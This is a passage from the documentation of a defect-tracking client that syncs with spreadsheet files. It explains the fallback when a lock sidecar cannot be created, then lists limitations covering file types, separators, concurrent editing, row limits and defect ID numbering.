If the directory holding the defect file is not writable, the sidecar cannot be created. The client then logs a warning and writes without a lock rather than failing an otherwise working setup.
:::

---

## Limitations

| Limitation                                          | Details                                                                                                                                                                                                                        |
| --------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| **`.xls` is read-only**                     | A legacy `.xls` file can only be read, so `file_type = ".xls"` requires `readonly = true`. Convert the file to `.xlsx` with [`migrate workbook`](../cli.md#migrate-workbook) to sync both ways.                          |
| **`.tsv` ignores `separator`**            | A`.tsv` file is always read and written tab-separated; a configured `separator` has no effect on it. Use `.txt` with `separator = "\t"` to take the delimiter from the configuration instead.                          |
| **Single-character separators only**          | `separator` must be exactly one character. A longer value fails the operation with`Unsupported separator '<value>' for '<file>'`, on reads as well as writes.                                                              |
| **Editing during a sync**                     | The client locks the file against other writers, but not against a person: avoid editing the spreadsheet while a sync is running. Note that Excel itself holds an exclusive lock on an open workbook, which makes writes fail. |
| **One file per project**                      | Only the first file matching`file_type` in a project directory is used. Additional files are ignored.                                                                                                                        |
| **Rows per worksheet**                        | An `.xlsx` sheet holds at most 1 048 576 rows. Creating a defect in the last 36 of them adds a warning; past the last one the create fails with an error. Move older defects to another file in time. |
| **`defect_id_starting_value` applies once** | It sets the number of the*first* generated ID only. Once the file carries IDs matching`id_prefix`, the next ID always continues from the highest existing one.                                                             |
